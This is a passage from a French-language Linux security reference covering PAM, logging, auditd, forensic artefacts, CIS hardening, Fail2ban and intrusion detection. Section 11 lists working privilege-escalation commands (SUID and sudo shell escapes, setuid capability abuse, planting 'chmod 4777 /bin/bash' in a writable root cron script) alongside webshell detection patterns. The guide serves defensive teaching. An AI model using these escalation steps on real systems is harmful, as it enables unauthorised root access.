MACs hmac-sha2-512,hmac-sha2-256
KexAlgorithms curve25519-sha256,ecdh-sha2-nistp521

# Relire la config
sudo sshd -t                        # Tester la config (dry run)
sudo systemctl reload sshd

# Clés SSH autorisées pour un utilisateur
cat ~/.ssh/authorized_keys
# Chaque ligne = une clé publique autorisée

# Générer une paire de clés SSH
ssh-keygen -t ed25519 -C "commentaire"
# Ou RSA 4096 bits
ssh-keygen -t rsa -b 4096 -C "commentaire"

# Copier sa clé publique sur un serveur
ssh-copy-id -i ~/.ssh/id_ed25519.pub user@serveur

# Voir les clés connues (known_hosts)
cat ~/.ssh/known_hosts
```

### PAM (Pluggable Authentication Modules)

```
PAM définit le processus d'authentification pour chaque service.
Fichiers dans /etc/pam.d/ : un fichier par service (sshd, sudo, login, su...)

Types de modules PAM :
  auth      → Vérifie l'identité (mot de passe, biométrie, MFA)
  account   → Vérifie les droits (compte actif, heures autorisées)
  session   → Actions au début/fin de session (montage, logs)
  password  → Mise à jour des credentials

Contrôles PAM :
  required   → Doit réussir, mais continue (pour ne pas révéler lequel a échoué)
  requisite  → Doit réussir, STOP immédiat si échec
  sufficient → Si réussi, on arrête là (suffisant)
  optional   → Non critique
```

```bash
# Exemple /etc/pam.d/sshd
cat /etc/pam.d/sshd

# Module important : pam_tally2 / pam_faillock (verrouillage après X échecs)
# Ajouter dans /etc/pam.d/sshd :
# auth required pam_faillock.so preauth silent deny=5 unlock_time=1800
# auth required pam_faillock.so authfail deny=5 unlock_time=1800

# Voir les comptes verrouillés
sudo faillock
sudo faillock --user alice           # Tentatives pour alice

# Déverrouiller un compte
sudo faillock --user alice --reset

# Module Google Authenticator (MFA TOTP)
# apt install libpam-google-authenticator
# /etc/pam.d/sshd : auth required pam_google_authenticator.so

# Politique de mots de passe (pam_pwquality)
cat /etc/security/pwquality.conf
# minlen = 12
# minclass = 3
# maxrepeat = 2
```

---

## 8. Logs et journalisation

### Syslog et rsyslog

```bash
# Configuration rsyslog
cat /etc/rsyslog.conf
ls /etc/rsyslog.d/

# Syntaxe de routage rsyslog :
# FACILITY.SEVERITY    DESTINATION
# auth,authpriv.*      /var/log/auth.log
# *.*;auth,authpriv.none  /var/log/syslog
# kern.*               /var/log/kern.log
# *.crit               /var/log/critical.log

# Facilités syslog (source du log)
# auth, authpriv = authentification
# kern = kernel
# cron = tâches planifiées
# daemon = services
# mail = messagerie
# user = programmes utilisateur
# local0-7 = usage personnalisé

# Envoyer les logs vers un serveur distant (SIEM)
# /etc/rsyslog.d/remote.conf :
# *.* @192.168.1.100:514      # UDP
# *.* @@192.168.1.100:514     # TCP (plus fiable)
```

### journald (systemd)

```bash
# Logs en temps réel
journalctl -f

# Logs d'un service spécifique
journalctl -u nginx -f
journalctl -u sshd --since "1 hour ago"

# Logs du kernel
journalctl -k

# Logs depuis le dernier boot
journalctl -b

# Logs d'un boot précédent
journalctl --list-boots           # Lister tous les boots
journalctl -b -1                  # Boot précédent

# Logs par priorité
journalctl -p err                 # Erreurs seulement
journalctl -p warning             # Warnings et +

# Plage temporelle
journalctl --since "2026-05-28 14:00" --until "2026-05-28 15:00"
journalctl --since yesterday

# Format JSON pour traitement
journalctl -o json | jq '.'
journalctl -o json-pretty | head -50

# Espace disque utilisé par journald
journalctl --disk-usage

# Logs par UID/GID
journalctl _UID=1001
journalctl _PID=1234

# Logs avec le binaire qui a généré l'entrée
journalctl _EXE=/usr/sbin/sshd
```

### auditd : audit système avancé

```bash
# Vérifier si auditd est actif
systemctl status auditd
sudo auditctl -s              # Statut

# Règles d'audit actives
sudo auditctl -l

# Ajouter des règles d'audit
# Surveiller les accès à /etc/passwd et /etc/shadow
sudo auditctl -w /etc/passwd -p rwxa -k identity_files
sudo auditctl -w /etc/shadow -p rwxa -k identity_files

# Surveiller les exécutions de commandes (execve)
sudo auditctl -a always,exit -F arch=b64 -S execve -k command_exec

# Surveiller les changements de permissions
sudo auditctl -a always,exit -F arch=b64 -S chmod,chown,fchmod -k perm_changes

# Surveiller les connexions réseau
sudo auditctl -a always,exit -F arch=b64 -S connect -k network_connect

# Rendre les règles persistantes
sudo nano /etc/audit/rules.d/audit.rules

# Rechercher dans les logs audit
sudo ausearch -f /etc/passwd              # Accès à /etc/passwd
sudo ausearch -m EXECVE -ts today         # Commandes aujourd'hui
sudo ausearch -ua 0 -ts recent            # Actions de root récentes
sudo ausearch -k identity_files           # Par clé de règle

# Rapports
sudo aureport --summary
sudo aureport --auth --summary
sudo aureport --exec --summary
sudo aureport --login --success --summary
sudo aureport --login --failed --summary
```

---

## 9. Forensics Linux : artefacts clés

### Artefacts de persistence

```bash
# 1. Crontabs (méthode la plus courante)
crontab -l                          # Utilisateur courant
for user in $(cut -f1 -d: /etc/passwd); do
  entries=$(crontab -u $user -l 2>/dev/null | grep -v "^#\|^$")
  [ -n "$entries" ] && echo "=== $user: $entries ==="
done
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
ls -la /var/spool/cron/crontabs/

# 2. Services systemd non-standard
systemctl list-unit-files --type=service | grep enabled
ls /etc/systemd/system/ | grep -v "^#"
cat /etc/systemd/system/*.service 2>/dev/null | grep -E "ExecStart|User"

# 3. Initscripts (SysV)
ls /etc/init.d/
ls /etc/rc*.d/

# 4. Profil et bashrc
cat /etc/profile
cat /etc/bash.bashrc
cat /etc/profile.d/*.sh 2>/dev/null
cat ~/.bashrc ~/.bash_profile ~/.profile 2>/dev/null

# 5. SSH authorized_keys (backdoor persistante)
find /home /root -name "authorized_keys" 2>/dev/null
cat /root/.ssh/authorized_keys 2>/dev/null
for home in $(awk -F: '{print $6}' /etc/passwd); do
  [ -f "$home/.ssh/authorized_keys" ] && echo "$home/.ssh/authorized_keys:" && cat "$home/.ssh/authorized_keys"
done

# 6. Modules kernel suspects (rootkits)
lsmod | grep -v "$(lsmod | awk '{print $1}' | sort)" 2>/dev/null
# Comparer avec une baseline connue

# 7. /etc/ld.so.preload (rootkit classique)
cat /etc/ld.so.preload 2>/dev/null
ls -la /etc/ld.so.preload 2>/dev/null

# 8. SUID binaires non standards
find / -perm -4000 -type f 2>/dev/null | sort
# Comparer avec liste de référence connue
```

### Historiques et traces d'activité

```bash
# Connexions passées
last -50                          # 50 dernières connexions (depuis /var/log/wtmp)
last -F                           # Avec timestamps complets
lastb                             # Tentatives échouées (depuis /var/log/btmp)
lastlog                           # Dernier login par utilisateur

# Historique shell par utilisateur
cat /root/.bash_history
cat /root/.zsh_history
cat /home/alice/.bash_history
# Tous les historiques
find /home /root -name ".*_history" 2>/dev/null | while read f; do
  echo "=== $f ==="; cat "$f"
done

# Fichiers récemment modifiés (dernières 24h)
find / -mtime -1 -type f 2>/dev/null | grep -v "/proc\|/sys\|/run\|/dev"

# Fichiers récemment accédés
find / -atime -1 -type f 2>/dev/null | grep -v "/proc\|/sys\|/run\|/dev"

# Fichiers dans /tmp et /var/tmp (souvent utilisés par malwares)
ls -laht /tmp/
ls -laht /var/tmp/
find /tmp /var/tmp -type f -executable 2>/dev/null

# Connexions réseau actives
ss -tulnp
lsof -i -n -P

# Processus tournant depuis des emplacements inhabituels
for pid in $(ls /proc | grep -E '^[0-9]+$'); do
  exe=$(readlink /proc/$pid/exe 2>/dev/null)
  if echo "$exe" | grep -qE "^/tmp|^/dev/shm|deleted"; then
    echo "SUSPECT PID $pid: $exe"
  fi
done
```

### Analyse d'un processus suspect

```bash
# Informations complètes sur un processus suspect (PID=1337)
ls -la /proc/1337/exe         # Exécutable (lien symbolique)
cat /proc/1337/cmdline        # Ligne de commande
cat /proc/1337/maps           # Mémoire mappée
cat /proc/1337/net/tcp        # Connexions TCP
ls -la /proc/1337/fd/         # Fichiers ouverts
cat /proc/1337/environ        # Variables d'environnement
cat /proc/1337/status         # Statut (UID, capabilities...)

# Extraire le binaire si supprimé du disque
cp /proc/1337/exe /tmp/binaire_recover
file /tmp/binaire_recover
md5sum /tmp/binaire_recover
sha256sum /tmp/binaire_recover

# Strings dans le binaire (recherche d'IoCs)
strings /tmp/binaire_recover | grep -E "http|https|\.onion|IP|password|C2|beacon"

# Analyse des librairies utilisées
ldd /proc/1337/exe 2>/dev/null
cat /proc/1337/maps | grep ".so"
```

### Analyse des logs d'authentification

```bash
# Brute force SSH : IPs avec > 10 tentatives
grep "Failed password" /var/log/auth.log \
  | awk '{print $11}' | sort | uniq -c | sort -rn | awk '$1>10'

# Connexions réussies (potentiel accès non autorisé)
grep "Accepted" /var/log/auth.log | awk '{print $9, $11, $1, $2, $3}'

# Escalades sudo
grep "COMMAND" /var/log/auth.log | grep sudo

# Utilisateurs créés ou modifiés
grep "useradd\|adduser\|usermod\|chpasswd" /var/log/auth.log

# Voir les tentatives sur btmp (binaire)
last -f /var/log/btmp | head -30
```

---

## 10. Hardening et durcissement

### CIS Benchmark Linux : contrôles prioritaires

```bash
# 1. Partitionnement (CIS 1.1)
# /tmp, /var, /home en partitions séparées
# Vérification :
mount | grep -E "/tmp|/var|/home"

# 2. Mises à jour automatiques (CIS 1.9)
dpkg -l unattended-upgrades       # Debian/Ubuntu
rpm -q dnf-automatic              # RHEL/CentOS

# 3. Supprimer les paquets inutiles (CIS 2.x)
dpkg -l xinetd inetd telnet rsh-client vsftpd nis 2>/dev/null | grep ^ii
# Désinstaller :
apt remove xinetd telnet rsh-client vsftpd nis 2>/dev/null

# 4. Services réseau non nécessaires (CIS 2.2)
ss -tulnp | grep LISTEN
# Désactiver tout ce qui n'est pas nécessaire

# 5. Synchronisation NTP (CIS 2.3)
systemctl status chronyd          # RHEL
systemctl status ntp              # Debian
timedatectl status

# 6. Paramètres kernel réseau (CIS 3.x)
# Désactiver l'IP forwarding (si pas un routeur)
cat /proc/sys/net/ipv4/ip_forward        # 0 = désactivé
echo 0 > /proc/sys/net/ipv4/ip_forward
# Permanent dans /etc/sysctl.conf :
# net.ipv4.ip_forward = 0

# Activer SYN cookies (protection SYN flood)
sysctl net.ipv4.tcp_syncookies                    # 1 = activé

# Désactiver ICMP broadcast
sysctl net.ipv4.icmp_echo_ignore_broadcasts

# Désactiver les redirections ICMP
sysctl net.ipv4.conf.all.accept_redirects         # 0
sysctl net.ipv4.conf.all.send_redirects           # 0

# Désactiver le source routing
sysctl net.ipv4.conf.all.accept_source_route      # 0
```

### Sysctl : paramètres de sécurité kernel

```bash
# Voir tous les paramètres
sysctl -a 2>/dev/null | grep -E "net.ipv4|kernel.randomize|fs.suid"

# Paramètres de sécurité recommandés (/etc/sysctl.d/99-security.conf)
cat << 'EOF' | sudo tee /etc/sysctl.d/99-security.conf
# ASLR (Address Space Layout Randomization)
kernel.randomize_va_space = 2

# Désactiver dump de la mémoire pour les binaires SUID
fs.suid_dumpable = 0

# Protection contre le hard link et symlink attacks
fs.protected_hardlinks = 1
fs.protected_symlinks = 1

# Empêcher la lecture du kernel log par les utilisateurs non-root
kernel.dmesg_restrict = 1

# Restreindre le ptrace (debug inter-processus)
kernel.yama.ptrace_scope = 1

# Réseau : désactiver les redirections
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.all.accept_source_route = 0
net.ipv4.tcp_syncookies = 1
net.ipv4.conf.all.rp_filter = 1
net.ipv6.conf.all.accept_redirects = 0
net.ipv6.conf.all.accept_source_route = 0
EOF

# Appliquer immédiatement
sudo sysctl -p /etc/sysctl.d/99-security.conf
```

### SSH hardening

```bash
# /etc/ssh/sshd_config durci
cat << 'EOF' | sudo tee /etc/ssh/sshd_config.d/hardening.conf
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
AuthorizedKeysFile .ssh/authorized_keys
PermitEmptyPasswords no
MaxAuthTries 3
MaxSessions 5
LoginGraceTime 30
ClientAliveInterval 300
ClientAliveCountMax 2
X11Forwarding no
AllowAgentForwarding no
AllowTcpForwarding no
PrintMotd no
Banner /etc/ssh/banner
UsePAM yes
Ciphers aes256-gcm@openssh.com,aes128-gcm@openssh.com,aes256-ctr
MACs hmac-sha2-512,hmac-sha2-256
KexAlgorithms curve25519-sha256,diffie-hellman-group16-sha512
EOF

sudo sshd -t && sudo systemctl reload sshd
```

### Fail2ban : protection brute force

```bash
# Installation
apt install fail2ban

# Configuration
cat /etc/fail2ban/jail.conf
cat /etc/fail2ban/jail.local     # Surcharge locale

# Configuration SSH dans /etc/fail2ban/jail.d/sshd.conf :
cat << 'EOF' > /etc/fail2ban/jail.d/sshd.conf
[sshd]
enabled = true
port = ssh
filter = sshd
logpath = /var/log/auth.log
maxretry = 3
bantime = 3600            # 1 heure de ban
findtime = 600            # Fenêtre de 10 minutes
EOF

sudo systemctl restart fail2ban

# Voir les IPs bannies
sudo fail2ban-client status sshd
sudo fail2ban-client banned

# Débannir une IP
sudo fail2ban-client set sshd unbanip 185.220.101.42
```

---

## 11. Vecteurs d'attaque et détection

### Escalade de privilèges : méthodologie

L'escalade de privilèges sur Linux suit une méthodologie systématique.

**Vecteur 1 : Binaires SUID exploitables**

```bash
# Chercher les SUID
find / -perm -4000 -type f 2>/dev/null

# Vérifier sur GTFOBins
# https://gtfobins.github.io/

# Exemples d'exploitation SUID
# SUID bash (si présent, exploitation triviale)
/bin/bash -p                     # -p préserve l'euid (root)

# SUID python
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# SUID find
find . -exec /bin/sh -p \; -quit

# SUID vim
vim -c ':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'
```

**Vecteur 2 : Sudo misconfiguration**

```bash
sudo -l                          # Voir les droits sudo

# Exploitations courantes via sudo
# sudo avec vim
sudo vim -c ':!/bin/bash'

# sudo avec less
sudo less /etc/passwd
!/bin/bash

# sudo avec python
sudo python3 -c 'import os; os.system("/bin/bash")'

# sudo avec ALL (trivial)
sudo /bin/bash

# sudo avec un script éditable
# Si le script appelé via sudo est éditable par l'utilisateur :
echo '/bin/bash' >> /opt/script.sh
sudo /opt/script.sh              # Lance bash en root
```

**Vecteur 3 : Capabilities**

```bash
# Trouver les capabilities exploitables
getcap -r / 2>/dev/null | grep -E "cap_setuid|cap_dac|cap_sys_admin"

# python3 avec cap_setuid
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# perl avec cap_setuid
/usr/bin/perl -e 'use POSIX; setuid(0); exec "/bin/bash"'
```

**Vecteur 4 : Crontabs writables**

```bash
# Scripts exécutés par cron en root et éditables
ls -la /etc/cron.d/
# Si un script cron root est writable par l'utilisateur courant :
echo 'chmod 4777 /bin/bash' >> /etc/cron.d/backup.sh
# Attendre l'exécution du cron
# bash -p   → root
```

**Vecteur 5 : Services vulnérables tournant en root**

```bash
# Services en root avec des versions vulnérables
ps aux | grep root | grep -v "^\[" | awk '{print $11}' | sort -u
# Identifier les versions et chercher des CVEs
dpkg -l nginx | grep ii   # Version Nginx
uname -r                  # Version kernel (chercher CVE kernel)
```

### Détection d'un intrusion

```bash
# Connexions réseau inhabituelles
ss -tulnp | grep -E "LISTEN|ESTABLISH"
lsof -i -n -P | grep ESTABLISHED | grep -v "(CLOSE_WAIT\|TIME_WAIT)"

# Processus sans TTY (reverse shells typiquement)
ps -ef | awk '$6 == "?"'
ps -ef | grep -v "?" | grep bash

# Processus tournant depuis /tmp
ls -laht /proc/*/exe 2>/dev/null | grep -v " -> /" | grep -E "tmp|shm"
for pid in $(ls /proc | grep -E '^[0-9]+$'); do
  exe=$(readlink /proc/$pid/exe 2>/dev/null)
  [[ "$exe" == /tmp* ]] && echo "SUSPECT PID $pid: $exe"
done

# Fichiers récents dans les répertoires suspects
find /tmp /var/tmp /dev/shm -newer /tmp -type f 2>/dev/null

# Connexions SSH actives
who
w
last | head -20

# Comptes avec UID 0 (devrait être seulement root)
awk -F: '$3 == 0 {print $1}' /etc/passwd

# Modifications récentes de /etc/passwd ou /etc/shadow
stat /etc/passwd /etc/shadow
find /etc -newer /etc/passwd -mtime -1 2>/dev/null

# Modules kernel non standards (rootkit possible)
lsmod | awk '{print $1}' | sort > /tmp/current_modules
# Comparer avec une baseline

# ld.so.preload non vide = rootkit probable
[ -s /etc/ld.so.preload ] && echo "ALERTE: /etc/ld.so.preload non vide" && cat /etc/ld.so.preload
```

### Web shells : détection

```bash
# Chercher des webshells dans la racine web
find /var/www -type f -name "*.php" \
  | xargs grep -l "exec\|system\|passthru\|shell_exec\|eval.*base64" 2>/dev/null

# Fichiers PHP récents dans la racine web
find /var/www -name "*.php" -newer /var/www/html/index.php -mtime -7 2>/dev/null

# Patterns de webshell courants
grep -r "base64_decode\|str_rot13\|gzinflate\|gzuncompress\|eval(" \
  /var/www/ 2>/dev/null | grep -v ".bak\|.log"

# Requêtes POST suspectes dans les logs Apache/Nginx
awk '"POST"' /var/log/nginx/access.log | grep '" 200 ' | \
  awk '{print $7}' | sort | uniq -c | sort -rn | head -20
```

---

## 12. Commandes essentielles

### Informations système

```bash
uname -a                          # Kernel et architecture
cat /etc/os-release               # Distribution
hostname                          # Nom de la machine
uptime                            # Durée de fonctionnement
w                                 # Utilisateurs connectés et charge
who                               # Utilisateurs connectés
id                                # UID/GID de l'utilisateur courant
whoami                            # Nom de l'utilisateur courant
```

### Utilisateurs et groupes

```bash
cat /etc/passwd                   # Comptes utilisateurs
cat /etc/group                    # Groupes
sudo cat /etc/shadow              # Hashes mots de passe
awk -F: '$3 == 0' /etc/passwd     # Comptes root (UID 0)
grep -v "nologin\|false" /etc/passwd # Comptes avec shell
last -20                          # 20 dernières connexions
lastb -20                         # 20 dernières tentatives échouées
sudo -l                           # Droits sudo de l'utilisateur courant
```

### Processus

```bash
ps aux                            # Tous les processus
ps -ef                            # Format complet
top                               # Interactif
htop                              # Interactif amélioré
pstree                            # Arborescence
pgrep nginx                       # PID de nginx
kill [PID]                        # Envoyer SIGTERM
kill -9 [PID]                     # Forcer l'arrêt (SIGKILL)
lsof -p [PID]                     # Fichiers ouverts par un processus
```

### Réseau

```bash
ip addr show                      # Interfaces réseau
ip route show                     # Routes
ss -tulnp                         # Ports et processus
lsof -i -n -P                    # Connexions réseau par processus
netstat -tulnp                    # Ancien équivalent
iptables -L -n -v                 # Règles pare-feu
tcpdump -i eth0 -nn               # Capture réseau
curl -v https://example.com       # Test HTTP
wget -qO- http://example.com      # Télécharger
nc -lvnp 4444                     # Écouter sur un port
```

### Fichiers et recherche

```bash
find / -name "*.conf" 2>/dev/null          # Chercher des fichiers
find / -perm -4000 -type f 2>/dev/null     # Fichiers SUID
find / -mtime -1 -type f 2>/dev/null       # Modifiés dans 24h
find / -writable -type f 2>/dev/null       # Fichiers éditables
locate fichier                              # Chercher par nom (index)
which python3                               # Chemin d'un binaire
type bash                                   # Type et chemin d'une commande
file /bin/bash                             # Type d'un fichier
stat fichier                               # Métadonnées (dates accès/modif)
md5sum fichier                             # Hash MD5
sha256sum fichier                          # Hash SHA-256
strings binaire | head -50                 # Chaînes dans un binaire
xxd fichier | head                         # Dump hexadécimal
```

### Audit rapide de sécurité

```bash
# UID 0 autres que root
awk -F: '$3==0 {print $1}' /etc/passwd

# SUID inhabituels
find / -perm -4000 -type f 2>/dev/null | sort

# Capabilities dangereuses
getcap -r / 2>/dev/null | grep -E "setuid|dac|sys_admin"

# Crontabs non-root
for u in $(cut -f1 -d: /etc/passwd); do crontab -u $u -l 2>/dev/null | grep -v "^#\|^$" && echo "---$u"; done

# Services en root
ps aux | awk '$1=="root" && $11!~"^\[" {print $11}' | sort -u

# Fichiers dans /tmp
find /tmp /var/tmp -type f 2>/dev/null

# ld.so.preload
cat /etc/ld.so.preload 2>/dev/null && echo "PRESENT"

# authorized_keys
find /home /root -name authorized_keys 2>/dev/null | xargs cat
```

---

## 13. Glossaire

| Terme | Définition |
|-------|-----------|
| **ASLR** | Address Space Layout Randomization, randomise les adresses mémoire pour compliquer les exploits |
| **auditd** | Daemon d'audit Linux, trace les syscalls et accès fichiers |
| **AppArmor** | MAC basé sur des profils par application, défaut Debian/Ubuntu |
| **capabilities** | Fractionnement des droits root en unités indépendantes |
| **cgroup** | Control Group, limite les ressources CPU/RAM/IO d'un groupe de processus |
| **chattr** | Change Attributes, modifie les attributs étendus d'un fichier (immutable, append-only) |
| **DAC** | Discretionary Access Control, modèle de permissions Unix classique (rwx) |
| **FHS** | Filesystem Hierarchy Standard, norme définissant l'arborescence Linux |
| **GTFOBins** | Base de données de binaires exploitables pour le PrivEsc |
| **iptables** | Pare-feu classique Linux basé sur Netfilter |
| **journald** | Daemon de logs systemd, stocke en format binaire |
| **kext** | Kernel Extension, module chargeant du code dans le noyau |
| **lsmod** | Lister les modules kernel chargés |
| **MAC** | Mandatory Access Control, politique de sécurité obligatoire (SELinux, AppArmor) |
| **namespace** | Isolation d'un aspect de l'environnement d'un processus (base des conteneurs) |
| **nftables** | Successeur moderne d'iptables |
| **PAM** | Pluggable Authentication Modules, framework d'authentification Unix |
| **PrivEsc** | Privilege Escalation, escalade de droits vers root |
| **/proc** | Pseudo-filesystem exposant les informations du kernel et des processus |
| **rsyslog** | Daemon de logs traditionnel basé sur le protocole syslog |
| **seccomp** | Secure Computing, filtre les syscalls autorisés pour un processus |
| **SELinux** | Security-Enhanced Linux, MAC basé sur des labels et une politique, défaut RHEL |
| **SGID** | Set Group ID, exécution avec les droits du groupe propriétaire |
| **SIP** | Non applicable Linux (terme macOS), voir DAC/MAC |
| **SUID** | Set User ID, exécution avec les droits du propriétaire du fichier |
| **Sticky bit** | Bit de protection des répertoires partagés (/tmp) |
| **sudoers** | Fichier de configuration des droits sudo |
| **syscall** | System Call, interface numérotée entre l'espace utilisateur et le kernel |
| **systemd** | Système d'init moderne (PID 1), gère services, logs, et montages |
| **XNU** | Non applicable Linux (terme macOS, noyau d'Apple) |

---

*Dernière mise à jour : mai 2026. Couvre les distributions Debian/Ubuntu et RHEL/CentOS, kernel Linux 6.x.*
